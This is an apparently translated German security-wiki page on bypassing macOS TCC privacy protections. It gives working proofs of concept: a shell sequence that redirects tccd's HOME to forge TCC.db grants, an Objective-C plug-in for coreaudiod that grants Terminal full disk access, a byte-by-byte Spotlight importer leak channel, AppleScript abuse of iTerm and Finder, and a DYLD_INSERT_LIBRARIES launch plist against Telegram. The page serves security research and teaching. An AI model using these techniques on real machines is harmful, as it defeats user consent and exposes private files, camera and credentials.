# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>TCC-Umgehungen unter macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Informationen zur TCC-Berechtigungsspeicherung und zur Zuordnung von Automation-Absendern und -Zielen finden Sie in der [TCC-Übersicht zu macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Nach Funktionalität

### <span class="translation-source-anchor" id="write-bypass"></span>Schreibumgehung

Das ist keine Umgehung, sondern einfach die Funktionsweise von TCC: **Schreibvorgänge werden nicht geschützt**. Wenn Terminal **keinen Lesezugriff auf den Schreibtisch eines Benutzers hat, kann es trotzdem darauf schreiben**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

Das **erweiterte Attribut `com.apple.macl`** wird der neuen **Datei** hinzugefügt, damit die **App der Ersteller** sie lesen kann.<sup>[[2]](#references)</sup>

### TCC-Clickjacking

Es ist möglich, **ein Fenster über die TCC-Eingabeaufforderung zu legen** , damit der Benutzer sie unbemerkt **akzeptiert** . Einen PoC findest du unter [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>TCC-Anfrage unter beliebigem Namen

Ein Angreifer kann **Apps mit beliebigen Namen erstellen** (z. B. Finder, Google Chrome …) und diese in der **`Info.plist`** eintragen, damit sie Zugriff auf einen TCC-geschützten Speicherort anfordern. Der Benutzer wird glauben, dass die legitime Anwendung diesen Zugriff anfordert.\
Außerdem ist es möglich, **die legitime App aus dem Dock zu entfernen und die gefälschte dort abzulegen**. Klickt der Benutzer dann auf die gefälschte App (die dasselbe Symbol verwenden kann), könnte sie die legitime App aufrufen, TCC-Berechtigungen anfordern und Schadsoftware ausführen, wodurch der Benutzer glaubt, die legitime App habe den Zugriff angefordert.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Weitere Informationen und ein PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSH-Umgehung

Standardmäßig verfügte ein Zugriff über **SSH über „Festplattenvollzugriff“**. Um dies zu deaktivieren, muss SSH aufgeführt, aber deaktiviert sein (durch Entfernen aus der Liste werden diese Berechtigungen nicht entzogen):<sup>[[2]](#references)</sup>

![TCC-Anfrage unter beliebigem Namen – SSH-Umgehung: Standardmäßig verfügte ein Zugriff über SSH über „Festplattenvollzugriff“. Um dies zu deaktivieren, muss SSH aufgeführt, aber deaktiviert sein (durch Entfernen aus der Liste werden diese Berechtigungen nicht entzogen)…](<../../../../../images/image (1077).png>)

Hier finden Sie Beispiele dafür, wie einige **Schadprogramme diesen Schutz umgehen konnten**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Beachten Sie, dass SSH jetzt nur aktiviert werden kann, wenn **Festplattenvollzugriff** gewährt wurde.

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Erweiterungen verarbeiten – CVE-2022-26767

Das Attribut **`com.apple.macl`** wird Dateien hinzugefügt, um **einer bestimmten Anwendung Leseberechtigungen dafür zu erteilen.** Dieses Attribut wird gesetzt, wenn eine Datei per **Drag-and-Drop\&** auf eine App gezogen wird, oder wenn ein Benutzer auf eine Datei **doppelklickt** , um sie mit der **Standardanwendung** zu öffnen.

Daher könnte ein Benutzer **eine schädliche App für alle Dateierweiterungen registrieren** und Launch Services aufrufen, um beliebige Dateien zu **öffnen** (sodass die schädliche App Leseberechtigung für diese Dateien erhält).<sup>[[23]](#references)</sup>

### iCloud

Mit der Berechtigung **`com.apple.private.icloud-account-access`** kann mit dem XPC-Dienst **`com.apple.iCloudHelper`** kommuniziert werden, der **iCloud-Tokens bereitstellt**.

**iMovie** und **Garageband** verfügten über diese und weitere Berechtigungen.

Weitere **Informationen** zum Exploit, mit dem sich über diese Berechtigung **iCloud-Tokens abrufen lassen** , finden Sie in diesem Vortrag: [**#OBTS v5.0: „Was passiert auf Ihrem Mac, bleibt in Apples iCloud?“! – Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Datenabfluss über Darwin-Benachrichtigungsnamen durch Spotlight-Importer

Ein Spotlight-Importer kann die Datei lesen, die Spotlight an seinen `GetMetadataForFile`-Callback übergibt, selbst wenn ein normaler Prozess ohne vollständigen Festplattenzugriff sie nicht lesen kann. Anders als bei einer [Code-Injektion in einen TCC-autorisierten Prozess](../macos-tcc-credential-and-data-theft.md) sind hierfür ein lokaler Zugriff, der die Installation eines Importers ermöglicht, und ein passendes Spotlight-Indizierungsereignis erforderlich. Der Importer läuft in einer Sandbox, aber Darwin-Benachrichtigungen, die nur einen Namen enthalten, können Bytes an einen Listener außerhalb dieser Sandbox übertragen. Dies ist ein Datenleckkanal, kein Weg zu Root-Rechten oder beliebigem Dateizugriff durch den Importer.<sup>[[24]](#references)</sup>

Deklarieren Sie den Zieldateityp unter `CFBundleDocumentTypes` → `LSItemContentTypes` in der `Info.plist` des Importers und installieren Sie dann das Bundle unter `~/Library/Spotlight/` oder unter `Contents/Library/Spotlight/` einer App. Prüfen Sie die Registrierung mit `mdimport -L`. Im [Abschnitt zu Spotlight-Importern](../../../../macos-auto-start-locations.md#spotlight-plugins) werden die Platzierung des Bundles und der Abgleich von Dateitypen erläutert. Der Importer erhält nur Dateien, für die Spotlight ihn auswählt; ein vorhandener Importer hat im Allgemeinen Vorrang. Unter macOS 26 Tahoe löste `mdimport -i` in den gemeldeten Tests nicht zuverlässig eine sofortige rekursive Indizierung aus, während `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` das erneute Importieren von UTIs anforderte, die dieser Importer beansprucht.<sup>[[24]](#references)</sup>

Starten Sie zum Testen des Kanals außerhalb der Sandbox einen Listener mit `notifyutil -w TEST_TEST_TEST` und senden Sie dann eine Benachrichtigung mit `CFNotificationCenterGetDarwinNotifyCenter()` sowie dem Objekt `NULL` und `userInfo`. Anders als eine verteilte Benachrichtigung mit einer `userInfo`-Nutzlast enthält die Darwin-Benachrichtigung nur ihren Namen. Für Binärdaten registrieren Sie den externen Listener mit `notify_register_dispatch` für die Dezimalnamen `0` bis `255`; ordnen Sie jeder Registrierung im Callback ihren Bytewert zu. Lesen Sie innerhalb von `GetMetadataForFile` nur den von Spotlight bereitgestellten `pathToFile` und senden Sie jedes Byte als dezimalen Benachrichtigungsnamen:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Der Listener rekonstruiert die Bytefolge, anstatt die TCC-geschützte Datei selbst zu lesen. Der veröffentlichte PoC stellte die ersten 64 Bytes von `knowledgeC.db` von einem Terminal ohne vollständigen Festplattenzugriff wieder her, während SIP unter macOS 26 aktiviert war. Dies ist ein Kanal mit geringer Bandbreite und keine zuverlässige Methode zum massenhaften Kopieren: Spotlight indiziert eine Zieldatei möglicherweise nicht oder nicht erneut, und gleichzeitig ausgeführte Importer können Benachrichtigungsdatenströme ineinander verschachteln. Weitere Mechanismen an der Sandbox-Grenze finden Sie unter [macOS-Sandbox-Debugging und -Umgehung](../../macos-sandbox/macos-sandbox-debug-and-bypass/).<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automatisierung

Eine App mit der Berechtigung **`kTCCServiceAppleEvents`** kann **andere Apps steuern**. Das bedeutet, dass sie möglicherweise **die den anderen Apps gewährten Berechtigungen missbrauchen kann**.<sup>[[2]](#references)</sup>

Weitere Informationen zu AppleScript finden Sie hier:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Wenn eine App beispielsweise **Automatisierungsrechte für `iTerm`** hat, etwa in diesem Beispiel, in dem **`Terminal`** Zugriff auf iTerm hat:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Zugriff auf iTerm

Terminal, das keinen vollständigen Festplattenzugriff (FDA) hat, kann iTerm aufrufen, das darüber verfügt, und damit Aktionen ausführen:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Zugriff auf Finder

Oder wenn eine App Zugriff auf Finder hat, könnte sie ein Skript wie dieses ausführen:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Durch das Verhalten der App

### CVE-2020–9934 – TCC <a href="#c19b" id="c19b"></a>

Der **tccd-Daemon im Userspace** verwendete die **`HOME`** -**Umgebungs** variable, um auf die TCC-Benutzerdatenbank unter folgendem Pfad zuzugreifen: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Laut [diesem Stack-Exchange-Beitrag](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) und da der TCC-Daemon über `launchd` in der Domäne des aktuellen Benutzers ausgeführt wird, ist es möglich, **alle an ihn übergebenen Umgebungsvariablen zu steuern** .<sup>[[19]](#references)</sup>\
Ein **Angreifer könnte also die `$HOME`-Umgebungs** variable in **`launchctl`** so festlegen, dass sie auf ein **kontrolliertes** **Verzeichnis** verweist, den **TCC** -Daemon **neu starten** , und dann **die TCC-Datenbank direkt ändern** , um sich selbst **alle verfügbaren TCC-Berechtigungen** zu erteilen, ohne den Endbenutzer jemals dazu aufzufordern.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 – Notizen

Notizen hatte Zugriff auf TCC-geschützte Speicherorte, aber eine neu erstellte Notiz wurde **an einem nicht geschützten Speicherort gespeichert**. Ein Angreifer konnte Notizen daher auffordern, eine geschützte Datei in eine Notiz zu kopieren, und anschließend auf die Daten am nicht geschützten Speicherort zugreifen:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 – Translokation

Die Binärdatei `/usr/libexec/lsd` mit der Bibliothek `libsecurity_translocate` verfügte über die Berechtigung `com.apple.private.nullfs_allow`, die das Erstellen eines **nullfs** -Einhängepunkts ermöglichte, sowie über die Berechtigung `com.apple.private.tcc.allow` mit **`kTCCServiceSystemPolicyAllFiles`** , um auf alle Dateien zuzugreifen.

Es war möglich, das Quarantäneattribut zu „Library“ hinzuzufügen und den XPC-Dienst **`com.apple.security.translocation`** aufzurufen. Daraufhin ordnete er Library dem Pfad **`$TMPDIR/AppTranslocation/d/d/Library`** zu, wo auf alle Dokumente in Library **zugegriffen** werden konnte.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 – FileProvider-Symlink-Race

Apps, die Dateioperationen an einen **privilegierten Hilfsprozess** (hier **`fileproviderd`** / `Files.app`) delegieren, kopieren oder verschieben Elemente **im Auftrag des Benutzers**. Der Kopiervorgang wird daher mit den Berechtigungen des Hilfsprozesses und nicht denen des aufrufenden Prozesses ausgeführt.

Jamf Threat Labs zeigte, dass die vor der Operation durchgeführte Symlink-Prüfung durch ein **Race-Condition-Angriff** umgangen werden kann: Anstatt den Symlink auf die **letzte** Pfadkomponente zu setzen (die geprüft wird), tauscht der Angreifer ein **Zwischenverzeichnis** im Pfad aus, **nachdem der Kopiervorgang bereits begonnen hat**. Der privilegierte Hilfsprozess folgt dann dem vom Angreifer kontrollierten Link und liest oder schreibt an TCC-geschützten Speicherorten, **ohne jemals eine Aufforderung anzuzeigen**.<sup>[[5]](#references)</sup>

Verzeichnisse, deren Pfad **nicht** durch eine zufällige UUID geschützt ist (beispielsweise `~/Library/Mobile Documents/com~apple~CloudDocs`), sind die einfachsten Ziele, da der Angreifer den vollständigen Pfad für den Race-Angriff vorhersagen kann.

> [!TIP]
> Das allgemeine Muster, nach dem man suchen sollte: **jeder privilegierte Prozess, der einen Pfad mehr als einmal auflöst** (Prüfen-dann-Verwenden oder wenn `rename()`/`copyfile()` Quell- und Zielpfad getrennt auflösen) kann ausgetrickst werden, indem ein Verzeichnis mitten im Pfad ausgetauscht wird. Nur `O_NOFOLLOW_ANY`, `openat()` auf einem bereits geöffneten Verzeichnis-FD oder `realpath()` + erneute Validierung schließen dieses Zeitfenster tatsächlich.

Weitere Informationen im [**Bericht der Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` kann mit `SQLITE_ENABLE_SQLLOG` kompiliert werden. Dadurch wird ein Protokollierungs-Hook hinzugefügt, der über Umgebungsvariablen gesteuert wird ([Upstream-`test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – für **jede geöffnete Datenbank** werden **eine Kopie der Datenbankdatei** und ein Protokoll der SQL-Anweisungen in `path` geschrieben (das Verzeichnis muss bereits vorhanden sein).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – bei jedem Öffnen/Anhängen einer DB **eine neue Kopie erstellen** , statt eine vorhandene wiederzuverwenden.
- **`SQLITE_SQLLOG_CONDITIONAL`** – eine Verbindung wird nur protokolliert, wenn neben der Haupt-DB eine `<database>-sqllog`-Datei vorhanden ist.

Wenn Sie diese Variable in einen Prozess einschleusen können, der über **FDA** verfügt und SQLite-Datenbanken öffnet, wird dieser bereitwillig **diese geschützten Datenbanken kopieren** und in einem Verzeichnis ablegen, das Sie kontrollieren. Da der Dateiname am Ziel aus angreifergesteuerten Daten abgeleitet wird, macht ein **am Ziel platzierter Symlink** aus demselben Grundmechanismus einen **beliebigen Dateischreibzugriff** mit den Berechtigungen des Zielprozesses.

### **SQLITE_AUTO_TRACE**

Wenn die Umgebungsvariable **`SQLITE_AUTO_TRACE`** gesetzt ist, beginnt die Bibliothek **`libsqlite3.dylib`** , alle SQL-Abfragen zu **protokollieren** . Viele Anwendungen verwendeten diese Bibliothek, sodass es möglich war, alle ihre SQLite-Abfragen zu protokollieren.<sup>[[22]](#references)</sup>

Mehrere Apple-Anwendungen verwendeten diese Bibliothek, um auf durch TCC geschützte Informationen zuzugreifen.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Nach Umgebungsvariablen-gesteuerten Dateischreibvorgängen suchen

Die beiden vorherigen Einträge sind Beispiele für dieselbe allgemeine Technik, und es lohnt sich, nach weiteren zu suchen: **In TCC-privilegierte Apps geladene Frameworks bieten oft Debugging-/Protokollierungs-Umgebungsvariablen, durch die der Prozess eine Datei an einem vom Aufrufer kontrollierten Pfad erstellt**.

Vorgehensweise zum Auffinden solcher Variablen:

1. Wählen Sie ein Ziel mit FDA oder einer anderen interessanten TCC-Berechtigung (`Music`, `TV`, `Terminal`, MDM-Agenten usw.) und listen Sie die verknüpften Frameworks auf (`otool -L`, `vmmap`).
2. Durchsuchen Sie diese Frameworks nach Zeichenfolgen mit `getenv`: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Legen Sie Kandidatenvariablen mit `launchctl setenv NAME /path/you/control` fest, starten Sie die App und beobachten Sie mit `fs_usage -w -f filesys <pid>` oder `sudo fs_usage | grep <path>`, was sie im Dateisystem tut.
4. Wenn der Prozess eine Datei in Ihrem Verzeichnis **erstellt oder umbenennt** , verfügen Sie über einen Schreib-Primitive: Legen Sie als Ziel einen Symlink fest (oder manipulieren Sie ein Verzeichnis im Pfad, wie oben bei CVE-2024-44131), um den Vorgang auf `~/Library/Application Support/com.apple.TCC/TCC.db` umzuleiten.

> [!TIP]
> Zwei Dinge schränken das ein. Erstens werden **`DYLD_*`-Variablen bei Binärdateien mit gehärteter Laufzeitumgebung ignoriert** , es sei denn, die App enthält die [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)-Berechtigung („ein boolescher Wert, der angibt, ob die App dynamischen Linker-Umgebungsvariablen ausgesetzt sein darf, mit denen Sie Code in den Prozess Ihrer App einschleusen können“) – siehe auch [Notarisierung: die gehärtete Laufzeitumgebung](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Zweitens entfernt Apple die Debug-Variablen einzelner Frameworks, sobald sie gemeldet werden. Daher funktioniert eine Variable, die in einer macOS-Version noch nutzbar war, in der nächsten oft nicht mehr. Wenn eine App nach dem Setzen einer solchen Variablen stillschweigend den Start verweigert, betrachten Sie diese Variable als bereits gefiltert.<sup>[[7]](#references)[[8]](#references)</sup>

Unter [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) finden Sie den entsprechenden Trick mit Linker-Variablen.

### Apple-Remote-Desktop

Als Root können Sie diesen Dienst aktivieren. Der **ARD-Agent erhält dann vollen Festplattenzugriff** , der anschließend von einem Benutzer missbraucht werden könnte, damit der Agent eine neue **TCC-Benutzerdatenbank** kopiert.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Über **NFSHomeDirectory**

TCC verwendet eine Datenbank im HOME-Ordner des Benutzers, um den Zugriff auf benutzerspezifische Ressourcen unter **$HOME/Library/Application Support/com.apple.TCC/TCC.db** zu steuern.\
Wenn es dem Benutzer also gelingt, TCC mit einer Umgebungsvariablen $HOME neu zu starten, die auf einen **anderen Ordner** verweist, könnte er eine neue TCC-Datenbank unter **/Library/Application Support/com.apple.TCC/TCC.db** erstellen und TCC dazu bringen, beliebigen Apps beliebige TCC-Berechtigungen zu erteilen.

> [!TIP]
> Beachten Sie, dass Apple für den **Wert von `$HOME`** die Einstellung im Profil des Benutzers im Attribut **`NFSHomeDirectory`** verwendet. Wenn Sie also eine Anwendung kompromittieren, die über Berechtigungen zum Ändern dieses Werts verfügt (**`kTCCServiceSystemPolicySysAdminFiles`**), können Sie diese Option mit einer TCC-Umgehung **für Angriffe nutzen** .

### <span class="translation-source-anchor" id="cve-20209934---tcc-1"></span>[CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 – Verzeichnisdienstprogramm](#cve-2020-27937-directory-utility-1)

### <span class="translation-source-anchor" id="cve-2021-30970---powerdir"></span>CVE-2021-30970 – Powerdir

Der **erste POC** verwendet [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) und [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/), um den **HOME** -Ordner des Benutzers zu ändern.

1. Rufen Sie einen _csreq_ -Blob für die Ziel-App ab.
2. Legen Sie eine gefälschte Datei _TCC.db_ mit den erforderlichen Zugriffsrechten und dem _csreq_ -Blob ab.
3. Exportieren Sie den Directory-Services-Eintrag des Benutzers mit [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Ändern Sie den Directory-Services-Eintrag, um das Home-Verzeichnis des Benutzers zu ändern.
5. Importieren Sie den geänderten Directory-Services-Eintrag mit [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Beenden Sie den _tccd_ -Prozess des Benutzers und starten Sie ihn neu.

Der zweite POC verwendete **`/usr/libexec/configd`** , für den `com.apple.private.tcc.allow` mit dem Wert `kTCCServiceSystemPolicySysAdminFiles` festgelegt war.\
Es war möglich, **`configd`** mit der Option **`-t`** auszuführen, sodass ein Angreifer ein **benutzerdefiniertes Bundle zum Laden angeben** konnte. Der Exploit **ersetzt** daher die Methode mit **`dsexport`** und **`dsimport`** , um das Benutzerverzeichnis zu ändern, durch eine Code-Injektion in **`configd`**.

Weitere Informationen finden Sie im [**Originalbericht**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Durch Prozessinjektion

Es gibt verschiedene Techniken, um Code in einen Prozess einzuschleusen und dessen TCC-Berechtigungen auszunutzen:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Die häufigste gefundene Prozessinjektion zur Umgehung von TCC erfolgt außerdem über **Plug-ins (Bibliothek laden)**.\
Plug-ins sind zusätzlicher Code, meist in Form von Bibliotheken oder Plists, der von der **Hauptanwendung geladen** wird und in deren Kontext ausgeführt wird. Wenn die Hauptanwendung also Zugriff auf durch TCC eingeschränkte Dateien hatte (aufgrund erteilter Berechtigungen oder Entitlements), **hat auch der benutzerdefinierte Code Zugriff darauf**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 – Directory Utility

Die Anwendung `/System/Library/CoreServices/Applications/Directory Utility.app` verfügte über das Entitlement **`kTCCServiceSystemPolicySysAdminFiles`**, lud Plug-ins mit der Erweiterung **`.daplug`** und **verwendete keine gehärtete** Laufzeitumgebung.

Um diese Sicherheitslücke auszunutzen, wird **`NFSHomeDirectory`** (unter Ausnutzung des zuvor genannten Entitlements) **geändert** , um die **TCC-Datenbank des Benutzers zu übernehmen** und TCC zu umgehen.

Weitere Informationen finden Sie im [**Originalbericht**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2020-29621---coreaudiod"></span>CVE-2020-29621 – Coreaudiod

Die Binärdatei **`/usr/sbin/coreaudiod`** verfügte über die Entitlements `com.apple.security.cs.disable-library-validation` und `com.apple.private.tcc.manager`. Das erste **ermöglichte die Codeinjektion** , das zweite gewährte Zugriff auf die **Verwaltung von TCC**.

Diese Binärdatei konnte **Plug-ins von Drittanbietern** aus dem Ordner `/Library/Audio/Plug-Ins/HAL` laden. Daher war es mit diesem PoC möglich, ein Plug-in zu **laden und die TCC-Berechtigungen auszunutzen** :<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Weitere Informationen finden Sie im [**Originalbericht**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Plug-ins der Geräteabstraktionsschicht (DAL)

Systemanwendungen, die über Core Media I/O einen Kamerastream öffnen (Apps mit **`kTCCServiceCamera`**), laden diese Plug-ins **innerhalb des Prozesses** . Sie befinden sich unter `/Library/CoreMediaIO/Plug-Ins/DAL` (nicht durch SIP geschützt).

Es genügt, dort eine Bibliothek mit dem üblichen **Konstruktor** abzulegen, um **Code einzuschleusen**.

Mehrere Apple-Anwendungen waren dafür anfällig.

### Firefox

Die Firefox-Anwendung verfügte über die Entitlements `com.apple.security.cs.disable-library-validation` und `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Weitere Informationen dazu, wie sich dies leicht ausnutzen lässt, finden Sie im [**Originalbericht**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Die Binärdatei `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` verfügte über die Entitlements **`com.apple.private.tcc.allow`** und **`com.apple.security.get-task-allow`**, wodurch Code in den Prozess eingeschleust und die TCC-Berechtigungen genutzt werden konnten.

### <span class="translation-source-anchor" id="cve-2023-26818---telegram"></span>CVE-2023-26818 – Telegram

Telegram verfügte über die Berechtigungen **`com.apple.security.cs.allow-dyld-environment-variables`** und **`com.apple.security.cs.disable-library-validation`**, sodass sie missbraucht werden konnten, um **Zugriff auf ihre Berechtigungen zu erhalten** , etwa zum Aufnehmen mit der Kamera. Die [**Nutzlast finden Sie im Bericht**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Beachten Sie, dass eine **benutzerdefinierte Plist-Datei** erstellt wurde, um die Bibliothek zu injizieren, und **`launchctl`** verwendet wurde, um sie zu starten. So wird die Umgebungsvariable zum Laden einer Bibliothek verwendet:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Über Aufrufe von open

Es ist möglich, **`open`** auch dann aufzurufen, wenn die Sandbox aktiv ist.

### <span class="translation-source-anchor" id="terminal-scripts"></span>Terminal-Skripte

Es ist ziemlich üblich, dem Terminal **vollen Festplattenzugriff (FDA)** zu gewähren, zumindest auf Computern, die von technisch versierten Personen verwendet werden. Außerdem können damit **`.terminal`** -Skripte aufgerufen werden.

